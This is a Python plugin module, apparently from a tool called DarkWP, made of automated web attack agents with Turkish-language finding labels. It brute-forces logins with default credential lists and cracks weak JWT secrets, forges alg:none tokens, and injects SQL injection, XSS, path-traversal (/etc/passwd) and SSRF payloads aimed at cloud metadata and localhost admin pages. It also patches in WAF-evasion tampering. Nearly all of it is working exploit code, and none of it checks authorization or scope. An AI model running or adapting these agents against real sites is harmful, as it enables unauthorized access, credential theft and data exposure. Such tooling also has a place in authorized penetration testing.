# agents/tier1.py — DarkWP Tier-1 eklentileri
import sys, re, json, time
from urllib.parse import urlparse, urljoin, urlsplit, urlunsplit

dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent

def _root(bus):
    return getattr(bus, "root", None) or (urlparse(bus.target).scheme + "://" + bus.host)

def _hidden(html):
    d = {}
    for m in re.finditer(r"<input[^>]+>", html or "", re.I):
        tag = m.group(0)
        nm = re.search(r'name=["\']([^"\']+)["\']', tag, re.I)
        tp = re.search(r'type=["\']([^"\']+)["\']', tag, re.I)
        vl = re.search(r'value=["\']([^"\']*)["\']', tag, re.I)
        if nm and tp and tp.group(1).lower() == "hidden":
            d[nm.group(1)] = vl.group(1) if vl else ""
    return d

EXTRA_CREDS = [("admin","admin"),("admin","password"),("admin","123456"),("admin","admin123"),
    ("admin","admin@123"),("admin","password123"),("administrator","administrator"),
    ("root","root"),("root","toor"),("root","123456"),("test","test"),("user","user"),
    ("admin","12345"),("admin","qwerty"),("admin","letmein"),("admin","welcome"),
    ("demo","demo"),("guest","guest"),("manager","manager"),("webmaster","webmaster")]
EXTRA_SECRETS = ["secret","password","123456","jwt","key","changeme","supersecret","test","admin",
    "s3cr3t","token","qwerty","letmein","123456789","jwtsecret","mysecret","dev","development",
    "your-256-bit-secret","secretkey","private","api","auth","access","changeme123","pass"]
EXTRA_PARAMS = ["debug","trace","test","mode","env","admin","is_admin","role","redirect_uri",
    "next","continue","return","dest","url","uri","file","filename","path","dir","folder",
    "page","view","template","include","load","read","data","json","xml","format","output",
    "callback","cb","q","query","search","s","filter","sort","order","limit","offset","id",
    "user","username","email","password","pass","token","key","apikey","api_key","secret",
    "cmd","exec","command","ping","host","ip","domain","site","src","image","img","video",
    "doc","download","export","import","lang","locale","currency","price","count","num"]

class AuthSessionAgent(Agent):
    name = "AuthSessionAgent"
    handles = ["authsess"]
    def discover(self, bus, http):
        for lf in bus.login_forms[:3]:
            bus.add_candidate({"type":"authsess","url":lf["url"],"form":lf,"score":8})
    def _try_login(self, bus, http, lf, u, p):
        try:
            page = http.request(lf["url"])
            hidden = _hidden(page.text) if page else {}
            data = dict(lf.get("data") or {})
            data.update(hidden)
            if lf.get("user"): data[lf["user"]] = u
            if lf.get("pw"): data[lf["pw"]] = p
            if (lf.get("method") or "GET").upper() == "GET":
                r = http.request(lf["url"], "GET", params=data)
            else:
                r = http.request(lf["url"], "POST", data=data)
            if not r: return False, r
            body = (r.text or "").lower()
            good = ["logout","dashboard","welcome","hosgeldin","sign out","my account","profile","panel"]
            bad = ["invalid","incorrect","wrong","failed","try again","not found","hatali","yanlis"]
            if any(w in body for w in good): return True, r
            if any(w in body for w in bad): return False, r
            urls = (r.url or "").lower()
            if any(k in urls for k in ("dashboard","account","profile","panel","admin")) and "login" not in urls and "signin" not in urls:
                return True, r
            if page and r.cookies and abs(len(r.text or "") - len(page.text or "")) > 40:
                return True, r
        except Exception:
            pass
        return False, None
    def exploit(self, cand, bus, http):
        if bus.data.get("authenticated"): return False
        lf = cand.get("form") or {}
        if not lf: return False
        for u, p in EXTRA_CREDS:
            ok, r = self._try_login(bus, http, lf, u, p)
            if ok:
                bus.data["authenticated"] = True
                bus.add_finding("Oturum acma basarili (CSRF-aware)","High",lf.get("url",""),f"{u}:{p}",
                    "login sonrasi oturum dogrulandi",exploited=True,confidence="kesin",
                    how=f"{u}:{p} ile POST; cerez/redirect dogrulandi",category="Auth")
                try:
                    rr = http.request(bus.target)
                    if rr: dw.parse_html(bus, bus.target, rr.text)
                except Exception: pass
                for pth in ("/admin","/dashboard","/account","/profile","/panel"):
                    uu = urljoin(_root(bus) + "/", pth.lstrip("/"))
                    rr = http.request(uu)
                    if rr and rr.status_code == 200 and len(rr.text or "") > 100:
                        low = (rr.text or "").lower()
                        if any(k in low for k in ("logout","dashboard","admin","panel","account")):
                            bus.add_finding("Oturumla korumali sayfaya erisim: " + pth,"High",uu,
                                "authenticated erisim","",exploited=True,confidence="olası",
                                how="login sonrasi GET " + uu,category="Auth")
                            break
                return True
        return False

class JWTDeepAgent(Agent):
    name = "JWTDeepAgent"
    handles = ["jwtd"]
    def discover(self, bus, http):
        toks = set()
        try:
            for u in [bus.target] + list(bus.links)[:6]:
                r = http.request(u)
                if not r: continue
                toks |= set(re.findall(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*", r.text or ""))
                for v in (r.headers or {}).values():
                    toks |= set(re.findall(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*", str(v)))
            for v in (bus.custom_headers or {}).values():
                toks |= set(re.findall(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*", str(v)))
        except Exception: pass
        for t in toks:
            bus.add_candidate({"type":"jwtd","url":bus.target,"token":t,"score":6})
    def exploit(self, cand, bus, http):
        tok = cand.get("token","")
        try:
            parts = tok.split(".")
            hdr = dw.b64d(parts[0]) if len(parts) > 0 else ""
            pay = dw.b64d(parts[1]) if len(parts) > 1 else ""
            sig = parts[2] if len(parts) > 2 else ""
            si = (parts[0] + "." + parts[1]).encode() if len(parts) > 1 else b""
            sec = None
            if sig:
                for s in EXTRA_SECRETS:
                    for alg in ("sha256","sha384","sha512","sha1"):
                        try:
                            if dw.base64.urlsafe_b64encode(dw.hmac.new(s.encode(), si, getattr(dw.hashlib, alg)).digest()).rstrip(b"=").decode() == sig:
                                sec = s; break
                        except Exception: pass
                    if sec: break
            analyzed = "header=" + hdr[:80] + " payload=" + pay[:80]
            if sec:
                bus.add_finding("JWT zayif secret (derin)","High",cand["url"],"secret=" + sec,analyzed,
                    exploited=True,confidence="kesin",how="HMAC brute (genis liste)",category="JWT")
                return True
            else:
                alg = ""
                try: alg = json.loads(hdr).get("alg","")
                except Exception: pass
                bus.add_finding("JWT analizi (derin)","Low",cand["url"],"alg=" + str(alg) + " token=" + tok[:24],
                    analyzed,exploited=False,how="decode + brute",category="JWT")
                if alg and alg.lower() != "none":
                    import base64 as _b64
                    def enc(o): return _b64.urlsafe_b64encode(json.dumps(o,separators=(",",":")).encode()).rstrip(b"=").decode()
                    none_tok = enc({"alg":"none","typ":"JWT"}) + "." + (parts[1] if len(parts) > 1 else "") + "."
                    for k, v in (bus.custom_headers or {}).items():
                        if tok in str(v):
                            hh = dict(bus.custom_headers); hh[k] = str(v).replace(tok, none_tok)
                            r = http.request(bus.target, headers=hh)
                            if r and r.status_code == 200:
                                bus.add_finding("JWT alg:none denemesi (olasi)","Medium",cand["url"],"alg none yanit 200",
                                    "",exploited=False,confidence="olası",how="Cookie/Header token degistirildi",category="JWT")
                            break
        except Exception: pass
        return False

class ParamMinerAgent(Agent):
    name = "ParamMinerAgent"
    handles = ["paramdeep"]
    def discover(self, bus, http):
        eps = []
        _qmap = {}
        for l in bus.links:
            b, _, q = l.partition("?")
            if b not in eps:
                eps.append(b); _qmap[b] = q
        cnt = 0
        names = list(dict.fromkeys((dw.PARAMS or []) + EXTRA_PARAMS))
        for ep in eps[:4]:
            if cnt >= 20: break
            base = http.request(ep)
            if not base: continue
            bl = len(base.text or ""); bs = base.status_code; btxt = base.text or ""
            for p in names[:50]:
                if cnt >= 20: break
                r = http.request(ep, params={p:"1"})
                if not r: continue
                if r.status_code != bs or abs(len(r.text or "") - bl) > 25 or dw.ratio(btxt, r.text or "") < 0.98:
                    base_data = dict(dw.parse_qsl(_qmap.get(ep, ""), keep_blank_values=True))
                    bus.add_point(ep,"GET",{p:"test"})
                    bus.add_candidate({"type":"paramdeep","url":ep,"method":"GET","data":base_data,
                                       "param":p,"score":7})
                    cnt += 1
    def exploit(self, cand, bus, http):
        point = {"url":cand["url"],"method":cand["method"],"data":cand.get("data") or {}}
        param = cand.get("param")
        if not param: return False
        r = dw.inject(http, point, param, "'")
        if r and dw.is_sql_error(r.text or ""):
            bus.add_finding("SQL Injection (param-mining)","High",cand["url"],"param=" + param,
                dw.clean(r.text or "")[:120],exploited=True,confidence="kesin",
                how=bus.curl(point,param,"'"),category="SQLi"); return True
        pl = 'dwpPM"><svg/onload=alert(1)>'
        r = dw.inject(http, point, param, pl)
        if r and pl in (r.text or ""):
            bus.add_finding("Reflected XSS (param-mining)","Medium",cand["url"],"param=" + param,
                "payload yansidi",exploited=True,confidence="kesin",
                how=bus.curl(point,param,pl),category="XSS"); return True
        r = dw.inject(http, point, param, "../../../../etc/passwd")
        if r and "root:x:0:0:" in (r.text or ""):
            bus.add_finding("LFI (param-mining)","High",cand["url"],"param=" + param,
                "passwd okundu",exploited=True,confidence="kesin",
                how=bus.curl(point,param,"../../../../etc/passwd"),category="LFI"); return True
        if any(h in param.lower() for h in ("url","uri","host","site","src","link","callback","domain")):
            tgt = "http://169.254.169.254/latest/meta-data/"
            r = dw.inject(http, point, param, tgt)
            if r and "ami-id" in (r.text or ""):
                bus.add_finding("SSRF (param-mining)","High",cand["url"],"param=" + param,
                    "metadata sizdi",exploited=True,confidence="kesin",
                    how=bus.curl(point,param,tgt),category="SSRF"); return True
        return False

class ApiDeepAgent(Agent):
    name = "ApiDeepAgent"
    handles = ["apideep"]
    def discover(self, bus, http):
        specs = []
        for pth in ("/openapi.json","/swagger.json","/v2/api-docs","/api-docs","/swagger/v1/swagger.json"):
            url = urljoin(_root(bus) + "/", pth.lstrip("/"))
            r = http.request(url)
            if not r or r.status_code != 200: continue
            try: spec = r.json()
            except Exception: continue
            if isinstance(spec, dict) and "paths" in spec: specs.append(spec)
        seen = set()
        for spec in specs:
            for pth, methods in (spec.get("paths") or {}).items():
                if not isinstance(methods, dict): continue
                full = urljoin(_root(bus) + "/", str(pth).lstrip("/"))
                for m, info in methods.items():
                    m = m.upper()
                    if m not in ("POST","PUT","PATCH","GET"): continue
                    data = {}
                    if isinstance(info, dict):
                        for prm in info.get("parameters", []) or []:
                            if isinstance(prm, dict) and prm.get("name"): data[prm["name"]] = "test"
                        rb = info.get("requestBody") or {}
                        try:
                            sch = rb.get("content", {}).get("application/json", {}).get("schema", {})
                            props = sch.get("properties", {}) if isinstance(sch, dict) else {}
                            for k in props: data[k] = "test"
                        except Exception: pass
                    key = (full, m, tuple(sorted(data.keys())))
                    if key in seen: continue
                    seen.add(key)
                    bus.add_point(full, m, data or {"id":"1"})
                    bus.add_candidate({"type":"apideep","url":full,"method":m,"data":data or {"id":"1"},"score":6})
        gql = None
        for gp in ("/graphql","/api/graphql","/v1/graphql","/query"):
            u = urljoin(_root(bus) + "/", gp.lstrip("/"))
            r = http.request(u,"POST",data='{"query":"{__typename}"}',headers={"Content-Type":"application/json"})
            if r and r.status_code == 200 and "__typename" in (r.text or ""):
                gql = u; break
        if gql:
            bus.add_candidate({"type":"apideep","url":gql,"method":"GRAPHQL","data":{},"score":7})
    def exploit(self, cand, bus, http):
        url = cand["url"]; m = (cand.get("method") or "GET").upper(); data = cand.get("data") or {}
        if m == "GRAPHQL":
            q = '{"query":"{__typename}"}'
            r = http.request(url,"POST",data=q,headers={"Content-Type":"application/json"})
            if r and r.status_code == 200:
                batch = '[' + ','.join(['{"query":"{__typename}"}'] * 10) + ']'
                rb = http.request(url,"POST",data=batch,headers={"Content-Type":"application/json"})
                if rb and rb.status_code == 200 and (rb.text or "").count("__typename") >= 5:
                    bus.add_finding("GraphQL batching acik","Medium",url,"10 sorgu tek istekte kabul edildi",
                        "",exploited=True,confidence="olası",how="batch query",category="API")
                    return True
            return False
        for k in list(data.keys())[:3]:
            d2 = dict(data); d2[k] = "'"
            if m == "GET":
                r = http.request(url,"GET",params=d2)
            else:
                r = http.request(url,m,data=json.dumps(d2),headers={"Content-Type":"application/json"})
                if r and r.status_code >= 400:
                    r = http.request(url,m,data=d2)
            if r and dw.is_sql_error(r.text or ""):
                bus.add_finding("SQL Injection (API/OpenAPI)","High",url,f"{m} {k}",
                    dw.clean(r.text or "")[:120],exploited=True,confidence="kesin",
                    how=f"{m} {url} {k}='",category="SQLi")
                return True
            pl = '<svg/onload=alert(1)>'
            d3 = dict(data); d3[k] = pl
            r2 = http.request(url,"GET",params=d3) if m == "GET" else http.request(url,m,data=d3)
            if r2 and pl in (r2.text or ""):
                bus.add_finding("XSS (API/OpenAPI)","Medium",url,f"{m} {k}","payload yansidi",
                    exploited=True,confidence="kesin",how=f"{m} {url} {k}={pl}",category="XSS")
                return True
        return False

class ContentDiggerAgent(Agent):
    name = "ContentDiggerAgent"
    handles = ["digfile"]
    def discover(self, bus, http):
        seen = set(); cnt = 0
        for l in list(bus.links)[:12]:
            sp = urlsplit(l)
            if not sp.path.endswith((".php",".asp",".aspx",".html",".jsp",".js")): continue
            base = urlunsplit((sp.scheme, sp.netloc, sp.path, "", ""))
            for ext in (".bak",".old","~",".save",".swp",".txt",".orig"):
                if cnt >= 12: break
                u = base + ext
                if u in seen: continue
                seen.add(u)
                r = http.request(u, allow_redirects=False)
                if r and r.status_code == 200 and len(r.text or "") > 20:
                    bus.add_candidate({"type":"digfile","url":u,"path":u,"score":5}); cnt += 1
            if cnt >= 12: break
    def exploit(self, cand, bus, http):
        u = cand["url"]; r = http.request(u, allow_redirects=False)
        if r and r.status_code == 200 and len(r.text or "") > 20:
            bus.add_finding("Yedek/ek dosya acik","Medium",u,"HTTP 200",dw.clean(r.text or "")[:120],
                exploited=True,confidence="kesin",how="curl -sk " + u,category="Files")
            return True
        return False

class PlannerGraphAgent(Agent):
    name = "PlannerGraphAgent"
    def followup(self, bus, http):
        try:
            ssrf = [f for f in bus.findings if f.get("category") == "SSRF"]
            if ssrf:
                for p in bus.points[:10]:
                    for param in list((p.get("data") or {}).keys()):
                        if any(h in param.lower() for h in ("url","uri","host","site","src","link")):
                            for tgt in ("http://127.0.0.1/admin","http://127.0.0.1/server-status"):
                                r = dw.inject(http, p, param, tgt)
                                if r and r.status_code == 200 and len(r.text or "") > 50:
                                    bus.add_finding("SSRF -> ic kaynak erisimi","High",p["url"],param,
                                        "ic yanit alindi",exploited=True,confidence="olası",
                                        how=bus.curl(p,param,tgt),category="SSRF")
                                    return
        except Exception: pass
        try:
            if bus.data.get("authenticated"):
                for pth in ("/admin","/dashboard","/manager","/console","/panel"):
                    uu = urljoin(_root(bus) + "/", pth.lstrip("/"))
                    r = http.request(uu)
                    if r and r.status_code == 200 and len(r.text or "") > 100:
                        low = (r.text or "").lower()
                        if any(k in low for k in ("admin","dashboard","panel","console","logout")):
                            bus.add_finding("Planner: oturumla panel erisimi " + pth,"High",uu,
                                "authenticated","",exploited=True,confidence="olası",
                                how="GET " + uu,category="Auth")
                            break
        except Exception: pass

if not getattr(dw.tamper_variants, "_dwp_patched", False):
    _orig_tamper = dw.tamper_variants
    def _tamper2(payload):
        vs = list(_orig_tamper(payload))
        try:
            for word in ("SELECT","UNION","SLEEP","OR","AND","WAITFOR"):
                if word in payload:
                    vs.append(payload.replace(word, word[0] + "".join(c.lower() if i % 2 else c for i, c in enumerate(word[1:]))))
            if " " in payload:
                vs.append(payload.replace(" ", "%09"))
        except Exception: pass
        out = []
        for v in vs:
            if v not in out: out.append(v)
        return out
    _tamper2._dwp_patched = True
    dw.tamper_variants = _tamper2
